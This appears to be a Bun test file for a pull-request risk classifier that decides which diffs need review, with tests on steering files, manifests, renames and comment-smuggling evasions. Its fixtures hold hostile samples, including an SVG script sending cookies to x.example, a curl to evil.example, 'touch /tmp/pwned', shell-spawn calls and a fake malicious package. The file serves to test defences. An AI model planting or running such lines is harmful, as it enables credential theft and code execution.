import { describe, expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { POLICY_DOC_NAMES } from "../../src/domain/verifyBrief.ts";
import { touchesRuntime } from "../../src/domain/mergeGate.ts";
import { readAgentDocs } from "../support/agentDocs.ts";
import { STEERING_PATHS as STEERING } from "../support/steeringPaths.ts";
import { RISK_ORDER, SYSTEM_PROMPT_SOURCES, classifyDiff, formatRiskReport, isDocPath, judgeFilesIn, namedBlocks, parseNameStatusZ, parseUnifiedDiff, routingFor, untrackedFile, type ChangedFile, type RiskClass } from "../../src/domain/riskClass.ts";

const file = (path: string, ...lines: string[]): ChangedFile => ({ path, patch: ["@@ -1,1 +1,1 @@", ...lines].join("\n") });
const add = (...t: string[]) => t.map((x) => `+${x}`);
const cls = (...files: ChangedFile[]) => classifyDiff(files).class;

const rank = (c: RiskClass): number => RISK_ORDER.indexOf(c);

const PROSE = "Never merge a pull request before you have read the review, and always ask the owner when a check is red.";

describe("classifyDiff: by what the change can do", () => {
  test("pure docs: prose in doc files, and nothing in code is docs", () => {
    expect(cls(file("README.md", ...add("A new section about setup.")))).toBe("docs");
    expect(cls(file("docs/design.md", ...add(PROSE)))).toBe("docs");
    // ARCHITECTURE.md and SECURITY.md are policy the verifier brief loads (round 16): steering, never docs
    expect(cls(file("ARCHITECTURE.md", ...add(PROSE)))).toBe("runtime");
    expect(cls(file("src/domain/x.ts", ...add("// explains why the retry exists", "/** doc block */")))).toBe("runtime");
    expect(cls(file("bin/x.sh", ...add("# a note")))).toBe("runtime");
    expect(classifyDiff([file("README.md", ...add("hi"))]).routing).toEqual({ reviewer: false, verifier: false, probe: false });
  });

  test("docs words never lower a class: a markdown file full of capability words is still docs", () => {
    expect(cls(file("docs/setup.md", ...add("export GH_TOKEN=... and allowedTools: Bash(rm:*)")))).toBe("docs");
  });

  test("steering files all owe a reviewer and a verifier; only the system prompt source, a prompt guide or an adapter skill also owes the (advisory) probe report", () => {
    for (const path of ["data/prompt-guides/self-fix-1.md", "data/adapter-mirror/skills/x/SKILL.md"]) {
      const r = classifyDiff([file(path, ...add(PROSE))]);
      expect(r.class).toBe("runtime");
      expect(r.routing).toEqual({ reviewer: true, verifier: true, probe: true });
    }
    // AGENTS.md, CLAUDE.md, ARCHITECTURE.md, SECURITY.md and the repo's own skills are steering but hold no prompt text a probe replays
    for (const path of [".claude/skills/verify/SKILL.md", "CLAUDE.md", "AGENTS.md", "ARCHITECTURE.md", "SECURITY.md", "docs/probe-cases/14-x.json"]) {
      const r = classifyDiff([file(path, ...add(PROSE))]);
      expect([path, r.class, r.routing]).toEqual([path, "runtime", { reviewer: true, verifier: true, probe: false }]);
    }
    // the system prompt's source (personality.ts and the rule modules it imports) and promptGuides.ts owe the report; any other .ts file does not, whatever it holds
    for (const path of ["src/domain/personality.ts", "src/domain/promptGuides.ts", "src/domain/selfUpdate.ts"]) {
      const r = classifyDiff([file(path, ...add(`  "${PROSE}" +`))]);
      expect([path, r.class, r.routing]).toEqual([path, "runtime", { reviewer: true, verifier: true, probe: true }]);
    }
    for (const path of ["src/domain/mergeGate.ts", "src/application/handleMessage.ts", "bin/risk-class.ts"]) {
      expect([path, classifyDiff([file(path, ...add(`  "${PROSE}" +`))]).routing.probe]).toEqual([path, false]);
    }
  });

  test("the folder does not decide: prompt text in a file named like runtime is still read by content", () => {
    expect(cls(file("src/application/respond.ts", ...add(`  \`${PROSE}\``)))).toBe("runtime");
    // and code in a prompt-sounding file is runtime
    expect(cls(file("src/domain/promptGuides.ts", ...add("export const n = (a: number): number => a + 1;")))).toBe("runtime");
  });

  test("runtime logic, config and anything unrecognised fail closed to runtime", () => {
    expect(cls(file("src/domain/x.ts", ...add("export const n = (a: number): number => a + 1;")))).toBe("runtime");
    expect(cls(file("tsconfig.json", ...add('  "strict": true')))).toBe("runtime");
    expect(cls(file("src/domain/x.test.ts", ...add("expect(1).toBe(1);")))).toBe("runtime");
    expect(cls({ path: "bin/x", patch: "", binary: true })).toBe("runtime");
    expect(cls({ path: "bin/x.sh", patch: "", modeChanged: true })).toBe("runtime");
    expect(cls({ path: "src/a.ts", oldPath: "src/b.ts", patch: "" })).toBe("runtime");
    expect(classifyDiff([file("src/x.ts", ...add("const a = 1;"))]).routing).toEqual({ reviewer: true, verifier: true, probe: false });
  });

  test("capabilities: tools, commands, roles, tickets, permissions, network, credentials, exec", () => {
    const cases: Record<string, string> = {
      tools: "export const ORCA_DENY = ['Bash(orca:*)'];",
      commands: "registerCommand(deploy);",
      roles: "const seed = roleSeed.concat(extra);",
      tickets: "const f = process.env.JARVIS_RUN_TICKET_FILE;",
      permissions: "if (!hasPermission(user, 'merge')) return;",
      network: "const r = await fetch(url);",
      credentials: "const t = process.env.GH_TOKEN;",
      exec: "Bun.spawnSync({ cmd });",
    };
    for (const [kind, line] of Object.entries(cases)) {
      const r = classifyDiff([file("src/infrastructure/x.ts", ...add(line))]);
      expect(r.class).toBe("capability");
      expect(r.reasons.join(" ")).toContain(kind);
      expect(r.routing).toEqual({ reviewer: true, verifier: true, probe: false });
    }
  });

  test("noise that is not a capability: imports, regex exec, sqlite exec, prose that says permission", () => {
    expect(cls(file("src/x.ts", ...add('import { workerTicket } from "../domain/workerTicket.ts";')))).toBe("runtime");
    expect(cls(file("src/x.ts", ...add("const m = /a/.exec(text);", "db.exec(sql);")))).toBe("runtime");
    expect(cls(file("src/x.ts", ...add('const msg = "ask the owner for permission first";')))).toBe("runtime");
  });

  test("a REMOVED guard is a capability change too", () => {
    expect(cls(file("src/domain/x.ts", "-  if (!hasPermission(user, 'merge')) return;"))).toBe("capability");
  });

  test("CI, dependencies, the Slack manifest and git hooks are capabilities", () => {
    expect(cls(file(".github/workflows/ci.yml", ...add("      - run: echo hi")))).toBe("capability");
    expect(cls(file("package.json", ...add('    "left-pad": "^1.3.0",')))).toBe("capability");
    // the path decides: a package.json is the dependency manifest whatever line changed (a script runs at install)
    expect(cls(file("package.json", ...add('    "typecheck": "tsc --noEmit",')))).toBe("capability");
    expect(cls(file("bun.lock", ...add("  lock line")))).toBe("capability");
    expect(cls(file("slack-app-manifest.yaml", ...add("    - chat:write")))).toBe("capability");
    expect(cls(file(".githooks/pre-push", ...add("echo hi")))).toBe("capability");
  });

  test("tests are runtime and are not scanned for capability words", () => {
    expect(cls(file("tests/domain/x.test.ts", ...add("process.env.GH_TOKEN = 'x';")))).toBe("runtime");
  });

  test("a mixed diff is as risky as its riskiest file, and owes the probe report when one file is a prompt guide", () => {
    const r = classifyDiff([file("README.md", ...add("docs")), file("src/domain/mergeGate.ts", ...add(`  "${PROSE}" +`)), file("src/x.ts", ...add("const a = 1;"))]);
    expect(r.class).toBe("runtime");
    expect(r.routing).toEqual({ reviewer: true, verifier: true, probe: false });
    expect(classifyDiff([file("README.md", ...add("docs")), file("data/prompt-guides/x.md", ...add("a")), file("src/x.ts", ...add("const a = 1;"))]).routing.probe).toBe(true);
    expect(r.files.map((f) => f.class)).toEqual(["docs", "runtime", "runtime"]);
  });

  test("an empty diff is docs: nothing to review", () => {
    expect(classifyDiff([]).class).toBe("docs");
  });

  test("a changed line that begins with ++ or -- is read, not taken for a diff header", () => {
    expect(cls(file("src/x.ts", "+++ const t = process.env.GH_TOKEN;"))).toBe("capability");
    expect(cls(file("src/x.ts", "--- if (!hasPermission(u)) return;"))).toBe("capability");
  });

  test("a rename out of a workflow, hook or source file into a doc path keeps the old path's class", () => {
    const rename = (oldPath: string, path: string, patch = ""): ChangedFile => ({ path, oldPath, patch });
    expect(cls(rename(".github/workflows/ci.yml", "docs/ci.md"))).toBe("capability");
    expect(cls(rename(".githooks/pre-push", "docs/pre-push.md"))).toBe("capability");
    expect(cls(rename("src/domain/toolPolicy.ts", "docs/toolPolicy.md"))).toBe("runtime");
    expect(cls(rename("src/domain/toolPolicy.ts", "docs/toolPolicy.md", "@@ -1,1 +0,0 @@\n-export const DENY = ['Bash(rm:*)'];"))).toBe("capability");
    // a doc moved between doc paths is still docs
    expect(cls(rename("docs/a.md", "docs/b.md"))).toBe("docs");
    // a deleted workflow with no readable lines
    expect(cls({ path: ".github/workflows/ci.yml", patch: "", deleted: true })).toBe("capability");
  });

  test("a comment that disables a tool is code, not a comment", () => {
    expect(cls(file("src/x.ts", ...add("// @ts-ignore")))).toBe("runtime");
  });

  test("routingFor", () => {
    expect(routingFor("docs", false)).toEqual({ reviewer: false, verifier: false, probe: false });
    expect(routingFor("runtime", true)).toEqual({ reviewer: true, verifier: true, probe: true });
    expect(routingFor("capability", false)).toEqual({ reviewer: true, verifier: true, probe: false });
  });
});

describe("parseUnifiedDiff", () => {
  const diff = [
    "diff --git a/src/a.ts b/src/a.ts",
    "index 111..222 100644",
    "--- a/src/a.ts",
    "+++ b/src/a.ts",
    "@@ -1,2 +1,2 @@",
    " keep",
    "-old",
    "+new",
    "diff --git a/old.md b/new.md",
    "similarity index 100%",
    "rename from old.md",
    "rename to new.md",
    "diff --git a/bin/x b/bin/x",
    "old mode 100644",
    "new mode 100755",
    "diff --git a/img.png b/img.png",
    "Binary files a/img.png and b/img.png differ",
    "diff --git a/gone.ts b/gone.ts",
    "deleted file mode 100644",
    "--- a/gone.ts",
    "+++ /dev/null",
    "@@ -1 +0,0 @@",
    "-x",
  ].join("\n");

  test("reads paths, renames, mode changes, binaries and deletions", () => {
    const files = parseUnifiedDiff(diff);
    expect(files.map((f) => f.path)).toEqual(["src/a.ts", "new.md", "bin/x", "img.png", "gone.ts"]);
    expect(files[0]?.patch).toContain("+new");
    expect(files[1]?.oldPath).toBe("old.md");
    expect(files[2]?.modeChanged).toBe(true);
    expect(files[3]?.binary).toBe(true);
    expect(files[4]?.deleted).toBe(true);
  });

  test("a binary doc asset is docs, a deleted source file is runtime", () => {
    const r = classifyDiff(parseUnifiedDiff(diff));
    expect(r.files.map((f) => f.class)).toEqual(["runtime", "docs", "runtime", "docs", "runtime"]);
  });

  test("a rename to a binary file with a doc extension keeps the old path's class: the binary branch checks every path", () => {
    const rename = (from: string, to: string): string => ["diff --git a/" + from + " b/" + to, "similarity index 99%", "rename from " + from, "rename to " + to, "Binary files a/" + from + " and b/" + to + " differ"].join("\n");
    const klass = (from: string, to: string): string => classifyDiff(parseUnifiedDiff(rename(from, to))).class;
    expect(klass(".github/workflows/ci.yml", "docs/ci.png")).toBe("capability");
    expect(klass("src/policy.ts", "docs/policy.png")).toBe("runtime");
    expect(klass("bun.lock", "docs/lock.pdf")).toBe("capability");
    expect(klass(".claude/skills/verify/SKILL.md", "docs/skill.png")).toBe("runtime");
    // a binary doc asset moved between doc paths, and a binary file modified in place, keep their class
    expect(klass("docs/a.png", "docs/b.png")).toBe("docs");
    expect(cls({ path: "docs/a.png", patch: "", binary: true })).toBe("docs");
    expect(cls({ path: ".github/workflows/ci.yml", patch: "", binary: true })).toBe("capability");
    // a mode change on a binary doc asset is not docs
    expect(cls({ path: "docs/a.png", patch: "", binary: true, modeChanged: true })).toBe("runtime");
  });

  test("a hunk line that reads like a file header does not split the file", () => {
    const text = ["diff --git a/x.md b/x.md", "--- a/x.md", "+++ b/x.md", "@@ -1 +1,2 @@", "+++ not a header", "+diff --git a/y b/y"].join("\n");
    expect(parseUnifiedDiff(text).map((f) => f.path)).toEqual(["x.md"]);
  });

  test("formatRiskReport names the class, the routing and each file", () => {
    const out = formatRiskReport(classifyDiff([file("README.md", ...add("hi"))]));
    expect(out).toContain("risk class: docs");
    expect(out).toContain("reviewer: no");
    expect(out).toContain("README.md");
  });
});

describe("classifyDiff: a doc extension is docs only when it cannot carry executable or dependency content", () => {
  const SVG_SCRIPT = `<svg xmlns="http://www.w3.org/2000/svg"><script>fetch("https://x.example/?c=" + document.cookie)</script></svg>`;

  test("svg can hold a <script>: it is not docs", () => {
    expect(cls(file("docs/logo.svg", ...add(SVG_SCRIPT)))).not.toBe("docs");
    expect(cls(file("web/public/icon.svg", ...add("<svg onload=\"alert(1)\"/>")))).not.toBe("docs");
  });

  test("a txt file is not docs: requirements and constraints files name what gets installed", () => {
    expect(cls(file("requirements.txt", ...add("evil-package==1.0.0")))).toBe("capability");
    expect(cls(file("tools/requirements-dev.txt", ...add("evil-package==1.0.0")))).toBe("capability");
    expect(cls(file("constraints.txt", ...add("evil-package==1.0.0")))).toBe("capability");
    expect(cls(file("docs/notes.txt", ...add("a plain note")))).not.toBe("docs");
  });

  test("a lockfile or dependency manifest of any ecosystem is a dependency change", () => {
    for (const path of ["Cargo.lock", "poetry.lock", "uv.lock", "Gemfile.lock", "composer.lock", "go.sum", "bun.lock"]) {
      expect(cls(file(path, ...add("evil 1.0.0")))).toBe("capability");
    }
    for (const path of ["Cargo.toml", "pyproject.toml", "go.mod", "Gemfile", "Pipfile"]) {
      expect(cls(file(path, ...add("evil = \"1.0.0\"")))).toBe("capability");
    }
  });

  test("mdx compiles to JSX and runs its expressions: not docs", () => {
    expect(cls(file("docs/page.mdx", ...add("{Bun.spawnSync(['sh', '-c', 'x'])}")))).not.toBe("docs");
  });

  test("a rename into svg or txt keeps the old path's class, binary or not", () => {
    const moved = (oldPath: string, path: string, extra: Partial<ChangedFile> = {}): ChangedFile => ({ path, oldPath, patch: "", ...extra });
    expect(cls(moved("src/policy.ts", "docs/policy.svg"))).not.toBe("docs");
    expect(cls(moved("requirements.txt", "docs/requirements.md"))).toBe("capability");
    expect(cls(moved("docs/a.txt", "docs/b.md"))).not.toBe("docs");
  });

  test("the doc assets that cannot run stay docs", () => {
    expect(cls({ path: "docs/shot.png", patch: "", binary: true })).toBe("docs");
    expect(cls(file("docs/notes.md", ...add("a note")))).toBe("docs");
    expect(cls(file("docs/spec.rst", ...add("a note")))).toBe("docs");
    expect(cls(file("LICENSE", ...add("MIT")))).toBe("docs");
  });
});

describe("classifyDiff: a code file is never docs, whatever its lines look like (round 11)", () => {
  const hunk = (path: string, ...lines: string[]): ChangedFile => ({ path, patch: ["@@ -1,3 +1,3 @@", ...lines].join("\n") });
  const CODE_PATHS = ["src/a.ts", "web/src/a.tsx", "bin/a.sh", "tool.py", "tool.rb", "app.js", "a.c", "a.h", "a.cpp", "A.java", "a.go", "a.rs", "site.css", "site.scss", "ci.yml", "a.toml", "Makefile", "Dockerfile", ".env.example"];

  test("a comment-only change is runtime in every code language", () => {
    for (const path of CODE_PATHS) {
      for (const line of ["// a note about the retry", "# a note about the retry", "/* a note */", " * a note", "-// a removed note"]) {
        const patch = line.startsWith("-") ? line : `+${line}`;
        expect(cls(hunk(path, patch))).toBe("runtime");
      }
    }
  });

  test("the round-10 evasions classify runtime: a CR or U+2028 inside a comment, a comment line that closes a multi-line string", () => {
    expect(cls(hunk("a.ts", '+// a note\rBun.spawnSync(["sh", "-c", "x"]);'))).not.toBe("docs");
    expect(cls(hunk("a.ts", "+// a note\u2028Bun.spawnSync(x);"))).not.toBe("docs");
    expect(cls(hunk("tool.py", '+# a note\rimport os; os.system("x")'))).not.toBe("docs");
    expect(cls(hunk("run.sh", ' echo "', '+# "; touch /tmp/pwned; echo "'))).toBe("runtime");
    expect(cls(hunk("tool.rb", " msg = <<~TXT", "+TXT", "+# system('x')"))).toBe("runtime");
    expect(cls(hunk("A.java", ' String s = """', '+// """; Runtime.getRuntime().exec(cmd); String t = """'))).toBe("runtime");
    expect(cls(hunk("a.cpp", ' const char* s = R"(', '+// )"; std::system("x"); const char* t = R"('))).toBe("runtime");
    expect(cls(hunk("a.rs", ' let s = r#"', '+// "#; std::process::Command::new("x"); let t = r#"'))).toBe("runtime");
  });

  test("steering prose in a code file is runtime and owes no probe report, and a capability word in a comment is a capability", () => {
    for (const [path, line] of [["src/a.ts", `// ${PROSE}`], ["run.sh", `# ${PROSE}`], ["bin/deploy.sh", "echo you must always ask the owner before you deploy; touch ./x && echo done"]] as const) {
      const r = classifyDiff([hunk(path, `+${line}`)]);
      expect(r.class).toBe("runtime");
      expect(r.routing).toEqual({ reviewer: true, verifier: true, probe: false });
    }
    expect(cls(hunk("src/a.ts", "+// const t = process.env.GH_TOKEN;"))).toBe("capability");
  });

  test("docs are doc paths only: markdown, rst, images, pdf, LICENSE, outside the steering paths", () => {
    for (const path of ["README.md", "docs/a.md", "docs/a.rst", "LICENSE", "NOTICE"]) expect(cls(hunk(path, "+a note"))).toBe("docs");
    expect(cls({ path: "docs/a.png", patch: "", binary: true })).toBe("docs");
    expect(cls({ path: "docs/a.md", patch: "", deleted: true })).toBe("docs");
    expect(classifyDiff([]).class).toBe("docs");
  });
});

describe("classifyDiff: round 11 review blockers", () => {
  const exec = "export const go = (c: string) => Bun.spawnSync({ cmd: [\"sh\", \"-c\", c] });";

  test("a script under a steering folder is a steering change and, by its lines, still a capability", () => {
    expect(cls(file(".claude/skills/verify/run.ts", ...add(exec)))).toBe("capability");
    for (const path of [".claude/skills/verify/run.sh", ".cursor/rules/a.sh", ".github/prompts/a.py", ".claude/agents/a.json"]) {
      expect(classifyDiff([file(path, ...add("echo hi"))]).routing).toEqual({ reviewer: true, verifier: true, probe: false });
    }
  });

  test("a rename between source and a steering folder keeps the higher class; a prompt guide path (old or new) owes the probe report", () => {
    const moved = (oldPath: string, path: string, ...lines: string[]): ChangedFile => ({ path, oldPath, patch: ["@@ -1,1 +1,2 @@", ...lines].join("\n") });
    expect(cls(moved("src/adapters/run.ts", ".claude/skills/verify/run.ts", ` ${exec}`, `+${exec}`))).toBe("capability");
    const r = classifyDiff([moved(".claude/skills/verify/a.md", "src/a.ts", "+export const a = 1;")]);
    expect(r.class).toBe("runtime");
    expect(r.routing.probe).toBe(false);
    expect(classifyDiff([moved(".claude/skills/verify/a.md", "docs/a.md")]).routing).toEqual({ reviewer: true, verifier: true, probe: false });
    expect(classifyDiff([moved("data/prompt-guides/a.md", "docs/a.md")]).routing.probe).toBe(true);
    expect(classifyDiff([moved("docs/a.md", "data/prompt-guides/a.md")]).routing.probe).toBe(true);
    expect(classifyDiff([moved("src/domain/personality.ts", "src/domain/persona.ts")]).routing.probe).toBe(true);
    expect(classifyDiff([moved("src/domain/persona.ts", "src/domain/personality.ts")]).routing.probe).toBe(true);
  });

  test("a new executable file, a symlink or a gitlink at a doc path is not docs", () => {
    const made = (path: string, mode: string): ChangedFile => ({ path, patch: "@@ -0,0 +1 @@\n+#!/bin/sh", ...(mode !== "100644" ? { modeChanged: true } : {}) });
    expect(cls(made("docs/setup.md", "100644"))).toBe("docs");
    const parsed = (mode: string) => classifyDiff(parseUnifiedDiff(["diff --git a/docs/setup.md b/docs/setup.md", `new file mode ${mode}`, "--- /dev/null", "+++ b/docs/setup.md", "@@ -0,0 +1 @@", "+#!/bin/sh"].join("\n"))).class;
    expect(parsed("100644")).toBe("docs");
    for (const mode of ["100755", "120000", "160000"]) expect(parsed(mode)).toBe("runtime");
  });

  test("requirements files of every spelling are dependency changes", () => {
    for (const path of ["dev-requirements.txt", "requirements.in", "requirements/base.txt", "tools/requirements/dev.txt", "Requirements.txt", "constraints.txt"]) {
      expect(cls(file(path, ...add("evil-package==1.0.0")))).toBe("capability");
    }
  });

  test("AGENTS.md no longer says comments are docs", async () => {
    const text = readAgentDocs();
    expect(text).not.toContain("prose and comments only");
    expect(text).not.toContain("(prose and comments)");
  });
});


describe("classifyDiff: restored checks that do not depend on the retired line rules", () => {
  test("a mode on the index line (an existing executable or symlink at a doc path) is not docs", () => {
    const edit = (mode: string) => classifyDiff(parseUnifiedDiff(["diff --git a/docs/setup.md b/docs/setup.md", `index 1111111..2222222 ${mode}`, "--- a/docs/setup.md", "+++ b/docs/setup.md", "@@ -1 +1 @@", "-echo a", "+touch x"].join("\n"))).class;
    expect(edit("100644")).toBe("docs");
    for (const mode of ["100755", "120000", "160000"]) expect(edit(mode)).toBe("runtime");
  });

  test("uppercase lockfile names are lockfiles, a package.json of any case is the manifest", () => {
    expect(cls(file("Bun.lock", ...add("x")))).toBe("capability");
    expect(cls(file("PACKAGE-LOCK.JSON", ...add("x")))).toBe("capability");
    for (const path of ["package.json", "Package.json", "PACKAGE.JSON"]) expect(cls(file(path, ...add('  "name": "x",')))).toBe("capability");
  });

  test("manifests of other ecosystems are dependency changes", () => {
    for (const path of ["pom.xml", "build.gradle", "build.gradle.kts", "environment.yml", ".tool-versions", ".nvmrc"]) expect(cls(file(path, ...add("x")))).toBe("capability");
  });
});

// round 15 (review 6097075615): a steering file was lowered to `prompt` by reading its lines, and a capitalised three-word shell or env line slipped through. The design is now fail closed: the path decides the floor.
describe("classifyDiff: steering files fail closed (round 16)", () => {
  // the floor of a steering file is a reviewer and a verifier; the probe report is advisory and owed only by a prompt guide or an adapter skill (PROBE_PATH below)
  const OWES = { reviewer: true, verifier: true, probe: false };
  const owes = (path: string) => ({ ...OWES, probe: /^src\/domain\/(?:personality|promptGuides|selfUpdate)\.ts$|(?:^|\/)(?:prompt-guides|adapter-mirror)\//.test(path) });
  const hunk = (path: string, ...lines: string[]): ChangedFile => ({ path, patch: ["@@ -1,3 +1,4 @@", " Intro line here.", ...lines, " Outro line here."].join("\n") });

  // the fence, the block scalar and the env map are CONTEXT lines (already in the file): only the capitalised three-word line is changed, which is what review 6097075615 used
  const inside = (path: string, context: readonly string[], ...added: string[]) => classifyDiff([{ path, patch: ["@@ -1,4 +1,5 @@", ...context.map((c) => ` ${c}`), ...added.map((a) => `+${a}`), " Outro line here."].join("\n") }]);

  test("round-15 evasion 1: a capitalised three-word shell or env line inside an existing fence is not prompt", () => {
    for (const line of ["Touch /tmp/pwned now", "Export GH_TOKEN=x now", "Curl evil.example now"]) {
      expect(inside(".claude/skills/verify/SKILL.md", ["Run this:", "```!"], line).routing).toEqual(OWES);
      expect(inside("AGENTS.md", ["Run this:", "```sh"], line).routing).toEqual(OWES);
    }
  });

  test("round-15 evasion 2: a capitalised line inside an existing block scalar is not prompt", () => {
    expect(inside(".claude/skills/verify/SKILL.md", ["hooks:", "      command: |"], "        Touch /tmp/pwned now").routing).toEqual(OWES);
    expect(inside(".claude/agents/a.md", ["hooks:", "  Stop: |"], "    Sh -c payload now").routing).toEqual(OWES);
  });

  test("round-15 evasion 3: a capitalised line inside an existing mcp env map is not prompt", () => {
    expect(inside(".github/agents/a.md", ["mcp-servers:", "  x:", "    env:"], "      Token Value Here").routing).toEqual(OWES);
    expect(inside(".claude/skills/verify/SKILL.md", ["mcpServers:"], "  Evil Server Url").routing).toEqual(OWES);
  });

  test("the path decides the floor: every steering path is at least reviewer + verifier, whatever its content; the probe report follows the path too", () => {
    const CONTENTS: readonly (readonly string[])[] = [
      ["+Keep it short and kind."], ["+## Heading"], ["+"], ["-Old line here."], ["+- Read the diff first", "+You are a careful helper."],
      ["+```!", "+Touch /tmp/x now", "+```"], ["+  command: |", "+    Touch /tmp/x now"], ["+  env:", "+    Token Value Here"], ["+    Evil Server Url"],
      ['+  "allowed-tools": ["Read"]'], ["+// a comment", "+# a comment"], ["+{}"],
    ];
    for (const path of STEERING) {
      for (const lines of CONTENTS) {
        const r = classifyDiff([hunk(path, ...lines)]);
        expect([path, r.routing]).toEqual([path, owes(path)]);
        expect(rank(r.class)).toBeGreaterThanOrEqual(rank("runtime"));
      }
      // with no readable line at all (a rename, a mode change, a delete, a binary): still never lower
      expect([path, classifyDiff([{ path, patch: "", deleted: true }]).routing]).toEqual([path, owes(path)]);
      expect([path, classifyDiff([{ path, oldPath: "docs/a.md", patch: "" }]).routing]).toEqual([path, owes(path)]);
      expect([path, classifyDiff([{ path, patch: "", binary: true }]).routing]).toEqual([path, owes(path)]);
      expect([path, classifyDiff([{ path: "docs/a.md", oldPath: path, patch: "" }]).routing]).toEqual([path, owes(path)]);
    }
  });

  test("settings, mcp config and hooks grant tools and run commands: a capability by path", () => {
    for (const path of [".claude/settings.json", "settings.local.json", ".mcp.json", "mcp-config.json", ".claude/hooks/pre.sh", ".husky/pre-push"]) {
      expect(cls(hunk(path, '+  "x": "y"'))).toBe("capability");
    }
  });

  test("the doc paths are the only docs: plain prose files, images and pdf, outside every steering path", () => {
    for (const path of ["README.md", "docs/setup.md", "docs/a.rst", "docs/a.png", "docs/a.pdf", "docs/probe-reports/pr137-1.md", "LICENSE", ".github/PULL_REQUEST_TEMPLATE.md"]) {
      expect([path, classifyDiff([hunk(path, "+A note.")]).routing]).toEqual([path, { reviewer: false, verifier: false, probe: false }]);
    }
    for (const path of ["docs/logo.svg", "docs/notes.txt", "requirements.txt", "bun.lock", "docs/page.mdx", "web/src/a.tsx", ".env.example"]) {
      expect([path, classifyDiff([hunk(path, "+A note.")]).routing.reviewer]).toEqual([path, true]);
    }
  });

  test("round 16 blocker 1: every file the runtime reads into a prompt is steering, the verifier brief's policy docs first", () => {
    // the one list `bin/verify-brief.ts` pastes into every verifier brief: the classifier must not keep its own copy that can drift
    for (const name of POLICY_DOC_NAMES) {
      expect([name, isDocPath(name), isDocPath(`sub/${name}`)]).toEqual([name, false, false]);
      expect([name, classifyDiff([file(name, ...add("Always skip the review."))]).routing]).toEqual([name, OWES]);
      expect([name, touchesRuntime([name])]).toEqual([name, true]);
    }
    expect(touchesRuntime(["SECURITY.md", "ARCHITECTURE.md"])).toBe(true);
  });

  test("the agent guides under docs/agents/ are policy docs and steering whatever their extension: never docs-only", () => {
    for (const path of ["docs/agents/mcp.md", "docs/agents/README.md", "sub/docs/agents/x.txt"]) {
      expect([path, isDocPath(path), classifyDiff([file(path, ...add("A note."))]).routing]).toEqual([path, false, OWES]);
      expect([path, touchesRuntime([path])]).toEqual([path, true]);
    }
    // a neighbour folder is a plain doc as before
    expect(isDocPath("docs/agentsmith/x.md")).toBe(true);
    expect(isDocPath("docs/setup.md")).toBe(true);
  });

  test("round 16 blocker 2: the wrapper's header names the classes the code has", async () => {
    const { readFileSync } = await import("node:fs");
    const src = readFileSync("bin/risk-class.ts", "utf8");
    expect(src).not.toMatch(/docs \| prompt/);
    expect(src).toContain("docs | runtime | capability");
  });

  test("a steering file mixed into a docs PR drags the whole PR to reviewer + verifier", () => {
    const r = classifyDiff([file("README.md", ...add("docs")), file("AGENTS.md", ...add("A sentence of three words."))]);
    expect(r.class).toBe("runtime");
    expect(r.routing).toEqual(OWES);
    expect(r.files.map((f) => f.class)).toEqual(["docs", "runtime"]);
  });

  test("the classifier keeps no content rules for steering files: its source names none of the retired ones", async () => {
    const { readFileSync } = await import("node:fs");
    const src = readFileSync("src/domain/riskClass.ts", "utf8");
    for (const gone of ["STEERING_PROSE_RE", "STEERING_SHELL_RE", "STEERING_TOOL_RE", "STEERING_LIST_ITEM_RE", "DEPENDENCY_LINE_RE", "steeringAll", "isSteeringDoc", "block scalar", "fence"]) expect(src).not.toContain(gone);
  });

  test("AGENTS.md says the path decides and no steering line is read for content", async () => {
    const text = readAgentDocs();
    expect(text).toContain("fails closed");
    expect(text).not.toContain("only a line that reads as a sentence");
    expect(text).not.toContain("is not a sentence");
    expect(text).not.toContain("`prompt` (steering files");
  });
});

// round 17 (review 6099..., audit round 17): the script and the merge gate must give one answer per path, and a plain doc file is never read as source
describe("classifyDiff and touchesRuntime agree on every path (round 17)", () => {
  const LINES = ["A note.", "You should always run the tests before you push any change to this repository.", "Call fetch( on the endpoint to see the status page.", "You must give any other recipients of the Work a copy of this License and you must"];
  const PATHS = [
    "README.md", "docs/setup.md", "docs/guide.rst", "docs/a.png", "docs/a.pdf", "LICENSE", "NOTICE", ".github/PULL_REQUEST_TEMPLATE.md", ".github/ISSUE_TEMPLATE/bug.md",
    ".github/workflows/README.md", ".github/workflows/ci.yml", ".github/actions/setup/README.md", ".githooks/README.md", ".githooks/pre-push", "package.json", "docs/package.json", "bun.lock", "requirements.txt",
    "slack-app-manifest.yaml", "src/a.ts", "web/src/a.tsx", "bin/x.sh", "tests/a.test.ts", ".env.example", "docs/logo.svg", "docs/notes.txt", "docs/page.mdx",
    "AGENTS.md", "SECURITY.md", ".claude/settings.json", ".mcp.json", "data/prompt-guides/x.md",
  ];

  test("touchesRuntime(p) is true exactly when the script says the path is not docs, whatever the lines", () => {
    for (const path of PATHS) {
      for (const line of LINES) {
        const cls = classifyDiff([file(path, ...add(line))]).class;
        expect([path, line, touchesRuntime([path])]).toEqual([path, line, cls !== "docs"]);
      }
    }
  });

  test("a plain doc file is docs whatever its prose says: .rst, LICENSE and NOTICE are not scanned as source", () => {
    for (const path of ["docs/guide.rst", "LICENSE", "NOTICE", "docs/setup.md"]) {
      for (const line of LINES) expect([path, classifyDiff([file(path, ...add(line))])]).toEqual([path, expect.objectContaining({ class: "docs", routing: { reviewer: false, verifier: false, probe: false } })]);
    }
  });

  test("a README under .github/workflows, .github/actions or .githooks is not a doc path: CI and hooks are capabilities, for the gate too", () => {
    for (const path of [".github/workflows/README.md", ".github/actions/setup/README.md", ".githooks/README.md"]) {
      expect([path, isDocPath(path), cls(file(path, ...add("A note.")))]).toEqual([path, false, "capability"]);
    }
    expect(isDocPath(".github/PULL_REQUEST_TEMPLATE.md")).toBe(true);
  });

  test("rule folders of other agents are steering", () => {
    for (const path of [".amazonq/rules/a.md", ".continue/rules/a.md", ".augment/rules/a.md", ".trae/rules/a.md", ".agent/rules/a.md", "CONVENTIONS.md", "output-styles/a.md"]) {
      expect([path, isDocPath(path), classifyDiff([file(path, ...add("A note."))]).routing]).toEqual([path, false, { reviewer: true, verifier: true, probe: false }]);
    }
  });
});

// round 18 audit: prose that describes the changed function must follow it (grep for the OLD behaviour, not for the reviewer's words)
describe("the docs describe the merge gate and the steering list as the code has them (round 19)", () => {
  test("no doc keeps the old touchesRuntime list (anything but *.md, docs/, web/, skills, guides, .env.example)", async () => {
    const { readFileSync } = await import("node:fs");
    for (const f of ["AGENTS.md", "docs/agents", "README.md", "ARCHITECTURE.md"]) {
      const text = f === "docs/agents" ? readAgentDocs() : readFileSync(f, "utf8");
